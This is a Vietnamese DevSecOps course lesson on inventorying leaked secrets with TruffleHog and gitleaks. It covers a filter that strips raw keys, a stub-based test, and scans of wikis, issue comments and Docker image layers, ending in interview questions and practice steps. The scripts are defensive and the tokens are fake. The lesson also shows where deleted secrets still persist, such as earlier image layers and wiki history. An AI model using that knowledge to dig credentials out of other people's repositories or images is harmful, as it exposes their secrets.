<p>Workflow và <code>quet-trufflehog.sh</code> ở trên chỉ giữ <code>verified,unknown</code>. Mật khẩu CSDL không xác thực được và mọi kết quả của detector tự viết (không có <code>verify</code>) sẽ <strong>không bao giờ hiện ra</strong>. Cần một lượt thứ hai, khác mục đích: cổng trả lời "có được merge không?", kiểm kê trả lời "còn gì cần người xem?". Kiểm kê chạy hằng tháng (hoặc hằng tuần), có <code>unverified</code>, không dùng <code>--fail</code>, không chặn ai.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1. Quét</span><span class="lz-t">--json qua ống</span><span class="lz-d">Chạy trên máy tin cậy. JSON thô có <code>Raw</code> không chạm đĩa, không vào log.</span></div><div class="lz-step"><span class="lz-k">2. Lọc</span><span class="lz-t">Chỉ giữ trường an toàn</span><span class="lz-d">Trạng thái, detector, commit, tệp, dòng. Bỏ mục đã có kết luận trong sổ.</span></div><div class="lz-step"><span class="lz-k">3. Giao</span><span class="lz-t">Ticket riêng tư</span><span class="lz-d">Security champion nhận, đính danh sách đã lọc, xoá tệp tạm.</span></div><div class="lz-step"><span class="lz-k">4. Ghi sổ</span><span class="lz-t">Kết luận có hạn</span><span class="lz-d">Lý do, người xem, ngày, ngày hết hạn.</span></div></div>
<p>Chép thêm <code>detectors.yml</code> (ở trên) vào <code>dso23/</code>. Script lấy cấu hình nằm cạnh nó, không lấy từ kho đang bị quét.</p>
<p>📄 <code>dso23/kiem-ke.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Kiểm kê định kỳ, có cả unverified, KHÔNG phải cổng. Cách dùng: kiem-ke.sh KHO SO_KET_LUAN TEP_RA
# Thoát: 0 đã lập xong danh sách (dù có phát hiện) · 2 hỏng, danh sách không tin được
set -uo pipefail
here="$(cd "$(dirname "$0")" &amp;&amp; pwd)"
repo="$(cd "&#36;{1:?thiếu đường dẫn kho}" &amp;&amp; pwd)" || exit 2

# JSON thô chỉ đi qua ống (pipe): không ghi ra đĩa, không in ra màn hình
if ! "&#36;{TRUFFLEHOG:-trufflehog}" git "file://$repo" --config="$here/detectors.yml" &#92;
    --results=verified,unknown,unverified --json --fail-on-scan-errors --no-update |
  node "$here/loc-ket-qua.mjs" "&#36;{2:?thiếu sổ kết luận}" "&#36;{3:?thiếu tệp ra}"; then
  echo "KIỂM KÊ HỎNG: đừng coi danh sách là đầy đủ"
  exit 2
fi</code></pre>
<p>📄 <code>dso23/loc-ket-qua.mjs</code></p>
<pre><code class="language-javascript">// Đọc JSON của TruffleHog từ stdin, ghi ra tệp CHỈ các trường an toàn (không Raw), bỏ mục đã có trong sổ.
import fs from 'node:fs';
import readline from 'node:readline';

const [ledgerFile, outFile] = process.argv.slice(2);
const today = new Date().toISOString().slice(0, 10);
const key = (x) =&gt; [x.detector, x.commit, x.file, x.line].join('|');
// Mục quá hạn (hoặc quên ghi hạn) không còn tác dụng
const ledger = JSON.parse(fs.readFileSync(ledgerFile, 'utf8'));
const known = new Set(ledger.filter((e) =&gt; e.expires &gt;= today).map(key));

const rows = [];
let skipped = 0, bad = 0;
for await (const line of readline.createInterface({ input: process.stdin })) {
  if (!line.trim()) continue;
  try {
    const r = JSON.parse(line);
    const { commit, file, line: at } = r.SourceMetadata.Data.Git;
    const status = r.Verified ? 'verified' : r.VerificationError ? 'unknown' : 'unverified';
    // Detector tự viết: tên bạn đặt nằm trong ExtraData.name
    const detector = r.DetectorName === 'CustomRegex' ? r.ExtraData.name : r.DetectorName;
    const row = { status, detector, commit, file, line: at };
    // Khoá verified không bao giờ được bỏ qua, dù sổ ghi gì
    if (status !== 'verified' &amp;&amp; known.has(key(row))) skipped++;
    else rows.push(row);
  } catch {
    bad++; // KHÔNG in dòng lỗi ra: nó có thể chứa bí mật
  }
}
fs.writeFileSync(outFile, rows.map((r) =&gt; JSON.stringify(r) + '&#92;n').join(''), { mode: 0o600 });
console.log(&#96;cần xem: &#36;{rows.length} · đã có kết luận trong sổ: &#36;{skipped} · dòng không đọc được: &#36;{bad}&#96;);
process.exitCode = bad ? 1 : 0;</code></pre>
<p><strong>Sổ kết luận không phải là trí nhớ của máy quét.</strong> TruffleHog không đọc sổ nào và lượt sau báo lại y nguyên; chính <code>loc-ket-qua.mjs</code> bỏ qua mục khớp đủ detector, commit, tệp và dòng. gitleaks thì có sẵn <code>--baseline-path</code> (↪ <a href="/courses/devsecops/learn?lessonSlug=dso-1-3-canh-bao">bài 1.3</a>, kèm các bẫy của nó). Chú thích <code>trufflehog:ignore</code> chỉ dùng được cho dòng còn trong mã: bạn không thêm được nó vào nội dung của commit cũ. Viết lại lịch sử làm mã commit đổi, mục trong sổ hết khớp và phát hiện hiện lại. Sổ không chứa bí mật; đổi sổ phải có người duyệt.</p>
<p>Thử bằng một <strong>bản giả</strong> in ba kết quả JSON tự dựng, trong đó chuỗi mẫu đã có trong sổ:</p>
<p>📄 <code>dso23/10-thu-kiem-ke.mjs</code></p>
<pre><code class="language-javascript">// Thử kiem-ke.sh bằng BẢN GIẢ in JSON tự dựng (máy soạn không có TruffleHog). Dữ liệu đều bịa.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { rand } from './lib.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const dir = path.resolve('tmp/dso23/kiem-ke');
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });

const secrets = [];
const result = (DetectorName, file, line, extra = {}) =&gt; {
  const Raw = rand(24);
  secrets.push(Raw);
  const Git = { commit: 'a1b2c3d', file, line };
  return JSON.stringify({ SourceMetadata: { Data: { Git } }, DetectorName, Verified: false, Raw, ...extra });
};
const json = [
  result('Postgres', '.env', 1),
  result('CustomRegex', 'sensor.js', 1, { ExtraData: { name: 'LabFlowIotKey' } }),
  result('CustomRegex', '.env.example', 1, { ExtraData: { name: 'LabFlowIotKey' } }),
];
fs.writeFileSync(path.join(dir, 'gia.jsonl'), json.join('&#92;n') + '&#92;n');
const stub = path.join(dir, 'trufflehog-json-gia.sh');
fs.writeFileSync(stub, &#96;#!/bin/sh&#92;ncat "&#36;{dir}/gia.jsonl"&#92;nexit "&#92;&#36;{FAKE_CODE:-0}"&#92;n&#96;, { mode: 0o755 });

// Sổ kết luận: một mục cho chuỗi mẫu, đã có người xem
const ledger = path.join(dir, 'so-ket-luan.json');
fs.writeFileSync(ledger, JSON.stringify([{
  detector: 'LabFlowIotKey', commit: 'a1b2c3d', file: '.env.example', line: 1,
  reason: 'chuỗi mẫu, không phải khoá', reviewer: 'champion', date: '2026-12-08', expires: '2099-01-01',
}], null, 2));

console.log('BẢN GIẢ (không phải TruffleHog thật)');
for (const code of ['0', '1']) {
  const out = path.join(dir, &#96;can-xem-&#36;{code}.jsonl&#96;);
  const r = spawnSync(path.join(here, 'kiem-ke.sh'), [dir, ledger, out],
    { encoding: 'utf8', env: { ...process.env, TRUFFLEHOG: stub, FAKE_CODE: code } });
  console.log(&#96;&#92;n--- máy quét thoát &#36;{code}&#92;n&#36;{r.stdout.trim()}&#92;n=&gt; kiểm kê thoát &#36;{r.status}&#96;);
  if (code === '0') {
    const list = fs.readFileSync(out, 'utf8');
    console.log(list.trim());
    const leaked = secrets.filter((s) =&gt; (list + r.stdout + r.stderr).includes(s)).length;
    console.log(&#96;số bí mật lọt vào tệp ra hoặc màn hình: &#36;{leaked}&#96;);
  }
}</code></pre>
<pre><code class="language-bash">chmod +x dso23/kiem-ke.sh   # Windows: chạy trong WSL
node dso23/10-thu-kiem-ke.mjs</code></pre>
<div class="out">BẢN GIẢ (không phải TruffleHog thật)

--- máy quét thoát 0
cần xem: 2 · đã có kết luận trong sổ: 1 · dòng không đọc được: 0
=&gt; kiểm kê thoát 0
{"status":"unverified","detector":"Postgres","commit":"a1b2c3d","file":".env","line":1}
{"status":"unverified","detector":"LabFlowIotKey","commit":"a1b2c3d","file":"sensor.js","line":1}
số bí mật lọt vào tệp ra hoặc màn hình: 0

--- máy quét thoát 1
cần xem: 2 · đã có kết luận trong sổ: 1 · dòng không đọc được: 0
KIỂM KÊ HỎNG: đừng coi danh sách là đầy đủ
=&gt; kiểm kê thoát 2</div>
<p>Đọc kết quả: 3 phát hiện vào, 1 đã có kết luận, 2 còn phải xem, không chuỗi bí mật nào lọt ra. Khi máy quét hỏng, kiểm kê thoát 2 dù vẫn đọc được vài dòng. Với kho thật:</p>
<pre><code class="language-bash">echo '[]' &gt; so-ket-luan.json     # lần đầu: sổ rỗng
./dso23/kiem-ke.sh REPO_DIR so-ket-luan.json can-xem.jsonl</code></pre>
<div class="callout warn"><p><strong>Chưa chạy với TruffleHog thật — trên máy bạn, cần thấy:</strong> <code>can-xem.jsonl</code> có commit và tệp của từng phát hiện, và không có trường <code>Raw</code>. Tên trường JSON lấy theo mã nguồn v3.100.1; nếu bản của bạn khác, script đếm "dòng không đọc được" và báo hỏng. <strong>Đạt khi</strong> một khoá giả <code>lf_live_…</code> đã commit hiện trong tệp với detector <code>LabFlowIotKey</code>.</p></div>
<p>Danh sách đã lọc vẫn chỉ đường tới bí mật. Đừng in nó vào log CI, đừng tải lên artifact, nhất là ở repo công khai. Lượt này có xác thực, nên các lưu ý ở mục "Xác thực là một hành động" vẫn áp dụng.</p>

<h3>Ngoài mã nguồn: wiki, issue, image</h3>
<p>Người ta hay dán khoá ở những chỗ "không phải code": trang wiki hướng dẫn deploy, bình luận issue kèm log lỗi, image Docker. Quét kho mã không đụng tới chúng. Demo dưới dùng gitleaks thật; JSON của issue và các lớp image là dữ liệu tự dựng, không gọi GitHub hay Docker.</p>
<p>📄 <code>dso23/05-ngoai-ma-nguon.mjs</code></p>
<pre><code class="language-javascript">// Ba chỗ nằm NGOÀI kho mã: wiki, issue, image. gitleaks THẬT; dữ liệu issue và lớp ảnh là tự dựng.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { repo, leaks, fakeToken } from './lib.mjs';

console.log('== 1. Wiki là một kho git RIÊNG');
const code = repo('app'); code.write('app.js', 'export default 1;&#92;n'); code.commit('init');
const wiki = repo('app.wiki');
wiki.write('Deploy.md', &#96;curl -H "Authorization: token &#36;{fakeToken()}" ...&#92;n&#96;); wiki.commit('deploy notes');
wiki.write('Deploy.md', 'Xem token trong kho bi mat.&#92;n'); wiki.commit('remove token');
console.log(&#96;quét kho mã        : &#36;{leaks(code.dir, ['git', '.']).length}&#96;);
console.log(&#96;quét kho wiki      : &#36;{leaks(wiki.dir, ['git', '.']).map((f) =&gt; f.RuleID).sort().join(', ')}&#96;);

console.log('&#92;n== 2. Issue và bình luận (JSON mẫu tự dựng, giống thứ API trả về)');
const issues = [{ number: 12, body: 'Upload anh bi loi 401', comments: [
  { body: 'Minh cung bi' },
  { body: &#96;Log cua minh:&#92;nGITHUB_TOKEN=&#36;{fakeToken()}&#92;nError 401&#96; },
] }];
const text = issues.flatMap((i) =&gt; [i.body, ...i.comments.map((c) =&gt; c.body)]).join('&#92;n&#92;n');
console.log(&#96;quét kho mã        : &#36;{leaks(code.dir, ['git', '.']).length}&#96;);
console.log(&#96;quét chữ của issue : &#36;{leaks(code.dir, ['stdin'], text).length}&#96;);

console.log('&#92;n== 3. Image: xoá ở lớp sau không gỡ khỏi lớp trước (cấu trúc lớp tự dựng, không dùng Docker)');
const img = path.resolve('tmp/dso23/image');
fs.rmSync(img, { recursive: true, force: true });
const put = (rel, data) =&gt; { const p = path.join(img, rel); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, data); };
const tar = (layer) =&gt; {
  const r = spawnSync('tar', ['-cf', &#96;&#36;{layer}.tar&#96;, '-C', layer, '.'], { cwd: path.join(img, 'work'), env: { ...process.env, COPYFILE_DISABLE: '1' } });
  if (r.status !== 0) throw new Error('tar lỗi');
  fs.mkdirSync(path.join(img, 'saved'), { recursive: true });
  fs.renameSync(path.join(img, 'work', &#96;&#36;{layer}.tar&#96;), path.join(img, 'saved', &#96;&#36;{layer}.tar&#96;));
};
put('work/layer1/app/.env', &#96;GITHUB_TOKEN=&#36;{fakeToken()}&#92;n&#96;);   // COPY . .
put('work/layer2/app/.wh..env', '');                              // RUN rm .env  → tệp "whiteout"
put('work/layer2/app/server.js', 'console.log("ok");&#92;n');
tar('layer1'); tar('layer2');
put('saved/config.json', JSON.stringify({ config: { Env: [&#96;NPM_TOKEN=&#36;{fakeToken()}&#96;] } })); // ENV trong Dockerfile
put('rootfs/app/server.js', 'console.log("ok");&#92;n');             // thứ bạn thấy khi vào container

console.log(&#96;hệ tệp cuối cùng trong container     : &#36;{leaks(img, ['dir', 'rootfs']).length}&#96;);
console.log(&#96;gói image, không mở tệp nén          : &#36;{leaks(img, ['dir', 'saved']).map((f) =&gt; path.basename(f.File)).join(', ') || 0}&#96;);
const deep = leaks(img, ['dir', 'saved', '--max-archive-depth=2']).map((f) =&gt; f.File.replace(/^saved&#92;//, '')).sort();
console.log(&#96;gói image, --max-archive-depth=2     : &#36;{deep.join(', ')}&#96;);</code></pre>
<pre><code class="language-bash">node dso23/05-ngoai-ma-nguon.mjs</code></pre>
<div class="out">== 1. Wiki là một kho git RIÊNG
quét kho mã        : 0
quét kho wiki      : curl-auth-header, github-pat

== 2. Issue và bình luận (JSON mẫu tự dựng, giống thứ API trả về)
quét kho mã        : 0
quét chữ của issue : 1

== 3. Image: xoá ở lớp sau không gỡ khỏi lớp trước (cấu trúc lớp tự dựng, không dùng Docker)
hệ tệp cuối cùng trong container     : 0
gói image, không mở tệp nén          : config.json
gói image, --max-archive-depth=2     : config.json, layer1.tar!app/.env</div>
<p><strong>Wiki</strong> của GitHub là một kho Git riêng (đuôi <code>.wiki.git</code>), có lịch sử riêng; sửa trang không xoá bản cũ. Hai tên quy tắc ở trên là cùng một token bị hai quy tắc bắt.</p>
<p><strong>Issue và pull request:</strong> sửa bình luận chưa đủ. Tài liệu GitHub nói ai có quyền đọc repo đều xem được lịch sử sửa; tác giả hoặc người có quyền ghi mới xoá được một bản sửa khỏi lịch sử. Và dù xoá, khoá vẫn phải thu hồi.</p>
<p><strong>Image</strong> gồm nhiều <strong>layer</strong> (lớp tệp xếp chồng). Xoá tệp ở lớp sau chỉ thêm một tệp đánh dấu tên <code>.wh.…</code> (whiteout, "che đi"); nội dung vẫn nằm ở lớp trước. Giá trị đặt bằng <code>ENV</code> thì nằm trong cấu hình image, không phải tệp nào trong container.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Cấu hình image</span><span class="lz-v">ENV NPM_TOKEN=… đọc được mà không cần chạy container.</span></div><div class="lz-layer"><span class="lz-k">Lớp 2: RUN rm .env</span><span class="lz-v">Chỉ chứa dấu che <code>.wh..env</code>.</span></div><div class="lz-layer"><span class="lz-k">Lớp 1: COPY . .</span><span class="lz-v">Vẫn chứa <code>.env</code> nguyên vẹn.</span></div></div>
<p><strong>Đọc ba dòng kết quả của phần 3.</strong> Cùng một image tự dựng, ba cách nhìn:</p>
<table><thead><tr><th>Dòng output</th><th>Máy quét nhìn gì</th><th>Kết quả nói gì</th></tr></thead><tbody><tr><td>hệ tệp cuối cùng trong container: <code>0</code></td><td>Chỉ các tệp bạn thấy khi vào container.</td><td>Sạch giả: <code>.env</code> đã bị che, nhưng vẫn nằm ở lớp 1.</td></tr><tr><td>không mở tệp nén: <code>config.json</code></td><td>Tệp rời trong gói; <code>layer1.tar</code> không được mở.</td><td>Chỉ bắt được token đặt bằng <code>ENV</code>.</td></tr><tr><td><code>--max-archive-depth=2</code>: thêm <code>layer1.tar!app/.env</code></td><td>Đi vào bên trong các tệp tar.</td><td>Tìm ra <code>.env</code> "đã xoá". Dấu <code>!</code> ngăn tên tệp tar với đường dẫn bên trong nó.</td></tr></tbody></table>
<p>Mặc định gitleaks <strong>không mở tệp nén</strong> (độ sâu 0). <code>--max-archive-depth</code> cho phép đi vào tối đa từng ấy tầng lồng nhau, giống mở hộp trong hộp. Ở gói tự dựng này tar lớp nằm ngay trong thư mục nên độ sâu 1 đã đủ. Tệp <code>docker save</code> là một tar chứa các tar lớp, tức hai tầng, vì thế bài dùng 2.</p>
<p>Cách phòng là đừng để bí mật đi vào image: liệt kê <code>.env</code> trong <code>.dockerignore</code>, và khi lúc build cần khoá thì dùng secret mount (<code>RUN --mount=type=secret,…</code>) thay vì <code>ARG</code> hay <code>ENV</code>. Lệnh TruffleHog tương ứng cho ba nguồn:</p>
<pre><code class="language-bash"># wiki: clone riêng rồi quét như một kho thường
git clone https://github.com/OWNER/REPO.wiki.git
trufflehog git file://REPO.wiki --results=verified,unknown

# kho + wiki + mô tả và bình luận của issue, PR (cần token CHỈ ĐỌC trong biến GITHUB_TOKEN)
trufflehog github --repo=https://github.com/OWNER/REPO &#92;
  --include-wikis --issue-comments --pr-comments --results=verified,unknown

# image: trong registry, trong Docker trên máy, hoặc tệp tar từ docker save
trufflehog docker --image ghcr.io/OWNER/APP:1.4.0 --results=verified,unknown
trufflehog docker --image docker://APP:1.4.0 --results=verified,unknown
trufflehog docker --image file://app.tar --results=verified,unknown</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có TruffleHog và không dùng Docker hay tài khoản GitHub) — trên máy bạn, cần thấy:</strong> kết quả ghi rõ nguồn (tệp trong wiki, đường dẫn issue, hoặc lớp của image). Chỉ thay <code>OWNER/REPO</code> bằng thứ của bạn. <strong>Đạt khi</strong> một khoá <em>giả</em> dán vào issue của repo thử riêng tư hiện ra khi thêm <code>unverified</code> vào <code>--results</code>.</p></div>
<p>README còn có <code>trufflehog github-experimental --repo … --object-discovery</code> để dò commit đã xoá hoặc bị ẩn trên GitHub. Nó được ghi là alpha, và có thể chạy từ 20 phút tới vài giờ tuỳ cỡ repo. Dùng khi điều tra sự cố, không đặt làm cổng.</p>
<p>Một "chỗ khác" nữa là <strong>log CI</strong>. Tháng 3/2025, action <code>tj-actions/changed-files</code> bị chèn mã làm lộ bí mật trong log (CVE-2025-30066). Bài học cho bài này có hai: ghim action theo SHA (<a href="/courses/devsecops/learn?lessonSlug=dso-8-2-ghim-action">bài 8.2</a>), và khi có sự cố như vậy, log cũ cũng là nơi phải tìm.</p>

<h3>Quét ra rồi: thứ tự xử lý, và đừng làm lộ thêm</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">verified</div><div class="lz-nsub">Báo người sở hữu, thu hồi và cấp mới, rồi xem nhật ký sử dụng.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">unknown</div><div class="lz-nsub">Quét lại; vẫn không rõ thì hỏi người sở hữu hoặc coi như còn sống.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">unverified đáng ngờ</div><div class="lz-nsub">Mật khẩu CSDL, khoá riêng, chuỗi kết nối: người đọc ngữ cảnh và quyết.</div></div></div><div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Ghi lại kết luận</div><div class="lz-nsub">Chuỗi mẫu, khoá đã thu hồi: ghi lý do, ngày, hạn. Ghi sổ thôi thì máy quét không tự bỏ qua; phải có bước lọc.</div></div></div></div>
<p>Báo cáo quét là một bản sao mới của mọi bí mật. Đầu ra <code>--json</code> có trường <code>Raw</code>. Đừng đưa nó vào artifact (tệp đính kèm lượt chạy CI), đừng dán vào ticket; ghi tên detector, tệp, commit và vài ký tự đầu như <code>lf_live_****</code>.</p>

<h3>Ở công ty làm thế nào</h3>
<ul><li><strong>Tuần đầu của intern DevOps:</strong> thường gặp là một job quét đã có sẵn. Việc được giao: đọc vì sao nó đỏ, tìm người sở hữu khoá, không tự ý xoá commit hay force-push.</li><li><strong>Hai tầng:</strong> cổng PR chặn bí mật mới; lượt quét định kỳ tạo ticket cho nợ cũ, có hạn xử lý theo mức nguy hiểm.</li><li><strong>Security champion</strong> (người đầu mối bảo mật của đội) nhận hàng chờ unverified; ngoại lệ phải có lý do, người duyệt, ngày hết hạn.</li><li><strong>Khi nhận bàn giao hay trước khi công khai repo:</strong> quét toàn bộ lịch sử một lần, lưu biên bản đã che khoá. Khách hàng có checklist bảo mật thường hỏi đúng bằng chứng này.</li><li><strong>Quyền tối thiểu:</strong> token cho lượt quét chỉ đọc; job quét không cầm bí mật deploy.</li></ul>

<h3>cuongthai.com hôm nay, và khi nào một VPS + script vẫn đủ</h3>
<div class="note-ct"><p>cuongthai.com chạy một VPS với Docker Compose, ảnh build ở máy nhà rồi đẩy lên GHCR, GitHub Actions chỉ chạy lint và typecheck, bí mật nằm trong tệp <code>.env</code> trên VPS. Việc đáng làm trước tiên không cần hạ tầng mới: quét toàn bộ lịch sử một lần bằng tay, kiểm <code>.dockerignore</code>, quét image trước khi đẩy. Một người làm, ít repo: một script chạy tay mỗi tuần hoặc một workflow theo lịch là đủ. Nền tảng gom cảnh báo, quét cả tổ chức, quét issue tự động chỉ đáng khi có nhiều người và nhiều repo.</p></div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>(Intern/Fresher) Đã xoá tệp chứa khoá và commit lại, còn gì phải làm?</strong><br>Trả lời mẫu: khoá vẫn ở commit cũ và mọi bản sao; tôi báo người phụ trách, thu hồi và cấp khoá mới, xem nhật ký sử dụng, rồi mới cân nhắc dọn lịch sử. <em>Đào sâu:</em> vì sao force-push chưa đủ? (fork, clone, pull request, bản lưu đệm). <em>Hay sai:</em> mở đầu bằng <code>git filter-repo</code>.</p>
<p><strong>(Intern/Fresher) verified khác unverified thế nào?</strong><br>Trả lời mẫu: verified là đã thử với dịch vụ và khoá còn dùng được; unverified là khớp mẫu nhưng không xác nhận được. <em>Đào sâu:</em> vì sao unverified vẫn có thể nguy hiểm? <em>Hay sai:</em> "unverified là báo nhầm".</p>
<p><strong>(1–2 năm) Thiết kế quét bí mật cho một repo nhiều năm tuổi.</strong><br>Trả lời mẫu: hook cho phản hồi sớm; cổng PR quét commit mới; lượt định kỳ quét toàn lịch sử, ưu tiên verified; nợ cũ có người nhận, ghi vào baseline của gitleaks (<code>--baseline-path</code>) hoặc, với TruffleHog, vào sổ kết luận mà mình tự lọc theo detector, commit, tệp (máy quét không tự nhớ); kiểm kê định kỳ có <code>unverified</code>; phân biệt mã thoát "hỏng" với "sạch". <em>Đào sâu:</em> vì sao không chặn PR bằng toàn lịch sử? <em>Hay sai:</em> chỉ kể tên công cụ, không nói ai xử lý kết quả.</p>
<p><strong>(3+ năm) Bật xác thực trong CI có rủi ro gì?</strong><br>Trả lời mẫu: bí mật được gửi ra ngoài để thử; cấu hình detector hoặc workflow do PR sửa được có thể đổi nơi nhận; dịch vụ lỗi sinh unknown; một số khoá không được phép thử theo hợp đồng. <em>Đào sâu:</em> bạn khoá cấu hình đó bằng cách nào? (Duyệt bắt buộc chỉ chặn merge, không chặn lượt <code>pull_request</code> đang chạy; muốn chặn lúc chạy thì để định nghĩa job ngoài tầm sửa của PR, ví dụ required workflow qua ruleset của tổ chức, hoặc chỉ xác thực trên nhánh đã bảo vệ và lượt PR dùng <code>--no-verification</code> mà PR không đổi được.) <em>Hay sai:</em> coi máy quét chỉ đọc nên vô hại.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol><li>Chạy <code>01-lich-su.mjs</code>, tự giải thích từng dấu <code>-</code> trước khi đọc lại phần giải thích.</li><li>Trong <code>01-lich-su.mjs</code>, ngay trước dòng <code>const places</code>, thêm <code>r.git('tag', 'old-spike', 'stash@{0}');</code> rồi chạy lại. Ghi ra hàng <code>stashed.js</code> ở cột <code>git (clone)</code> đổi thế nào và vì sao.</li><li>Chạy <code>03-xac-thuc.mjs</code>. Sửa cho nhà cung cấp trả <code>429</code> thay vì <code>503</code> và dự đoán bảng trước khi chạy.</li><li>Trên repo của chính bạn: <code>gitleaks git . --redact</code>, và đưa <code>git log --all --format=%B</code> qua <code>gitleaks stdin --redact</code>. Nếu có phát hiện thật, thu hồi trước.</li><li>Nếu đã cài TruffleHog: trước hết bỏ dòng tag vừa thêm ở bước 2, chạy lại <code>node dso23/01-lich-su.mjs</code> rồi mới quét (kho cũ có thể đã mất 2 token sau <code>02-moi-object.mjs</code>). Chạy lệnh <code>--no-verification --no-update</code> trên <code>tmp/dso23/labflow</code> và lập bảng sáu hàng như bước 1.</li></ol><p><strong>Đạt khi:</strong> ở bước 2, cột <code>git (clone)</code> của <code>stashed.js</code> chuyển từ <code>-</code> sang <code>THẤY</code>; ở bước 3, bảng in ra khớp dự đoán; ở bước 4, bạn có hai kết quả quét (kể cả "không có gì") ghi lại cùng ngày.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">History scan (quét lịch sử)</span><span class="v">Tìm bí mật trong mọi thay đổi đã commit, không chỉ tệp hiện tại.</span></div><div class="kv"><span class="k">Detector (bộ phát hiện)</span><span class="v">Phần máy quét biết nhận một loại khoá, có thể kèm bước xác thực.</span></div><div class="kv"><span class="k">Verified (đã xác thực)</span><span class="v">Khoá đã thử với dịch vụ và còn hiệu lực.</span></div><div class="kv"><span class="k">Unknown (chưa kết luận)</span><span class="v">Bước xác thực gặp lỗi.</span></div><div class="kv"><span class="k">Webhook (địa chỉ nhận gọi về)</span><span class="v">URL mà công cụ gửi yêu cầu HTTP tới.</span></div><div class="kv"><span class="k">Layer (lớp image)</span><span class="v">Một tầng thay đổi tệp; tầng sau che được nhưng không xoá tầng trước.</span></div><div class="kv"><span class="k">Exit code (mã thoát)</span><span class="v">Con số chương trình trả về; CI dựa vào nó để xanh hay đỏ.</span></div></div>

<h3>📌 Tóm tắt</h3>
<ul><li>Bí mật trong commit cũ, nhánh khác hay stash vẫn là bí mật; quét tệp hiện tại không thấy.</li><li>Mỗi lệnh quét có phạm vi riêng: lời nhắn commit, commit mồ côi, wiki, issue, image cần được hỏi tới riêng.</li><li>Xác thực giúp xếp ưu tiên; unverified và unknown không đồng nghĩa an toàn.</li><li>Cổng phải phân biệt sạch, có bí mật và máy quét hỏng; nhớ <code>--fail</code> và lấy đủ lịch sử.</li><li>Xác thực gửi bí mật đi: chỉ quét thứ mình được phép, khoá cấu hình quyết định nơi gửi.</li><li>Tìm ra rồi thì thu hồi trước, và đừng biến báo cáo quét thành bản sao lộ mới.</li></ul>
<a class="link-card" href="https://github.com/trufflesecurity/trufflehog" target="_blank" rel="noopener">
  <span class="lc-ico">🐷</span>
  <span class="lc-body"><span class="lc-title">TruffleHog — README</span><span class="lc-sub">Cài đặt, các nguồn quét, ba loại kết quả, mã thoát, GitHub Action, detector tự viết.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks — README</span><span class="lc-sub">Các lệnh git, dir, stdin và cờ --max-archive-depth.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Removing sensitive data</span><span class="lc-sub">Vì sao thu hồi trước, và những nơi commit cũ vẫn còn sau khi viết lại lịch sử.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/communities/moderating-comments-and-conversations/tracking-changes-in-a-comment" target="_blank" rel="noopener">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Tracking changes in a comment</span><span class="lc-sub">Ai xem được lịch sử sửa bình luận, ai xoá được một bản sửa.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/build/building/secrets/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Docker Docs — Build secrets</span><span class="lc-sub">Secret mount thay cho ARG/ENV khi lúc build cần khoá.</span></span>
</a>
<a class="link-card" href="https://github.com/opencontainers/image-spec/blob/main/layer.md" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">OCI image spec — Layers</span><span class="lc-sub">Cách các lớp chồng lên nhau và tệp whiteout che tệp lớp dưới.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">Thông báo về vụ action bị chèn mã làm lộ bí mật trong log CI.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.4 — GitHub secret scanning and push protection|||2.4 — Quét bí mật và push protection của GitHub",
      slug: "dso-2-4-push-protection",
      type: "LESSON",
      isFreePreview: true,
      description: "Chặn khoá ngay lúc push bằng push protection, bỏ qua có lý do và nhật ký, mẫu tuỳ chỉnh và chương trình đối tác — tự dựng cửa chặn bằng pre-receive và gitleaks để thấy cơ chế.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.4 · Secret scanning and push protection</span>
<h2>Block at the door of the repository: the Git server rejects a push that carries a key, and every exception leaves a name</h2>
<p class="lead">The hook from lesson 2.2 lives on each developer's machine and anyone can switch it off. This lesson moves the check to the server side with GitHub's <strong>secret scanning</strong> and <strong>push protection</strong>. Afterwards you can enable both, fix a blocked push, write a pattern for your project's own keys, review who bypassed a warning, and explain why "the partner revokes the key" is not a guarantee.</p>

<h3>What you already know, and what comes next</h3>
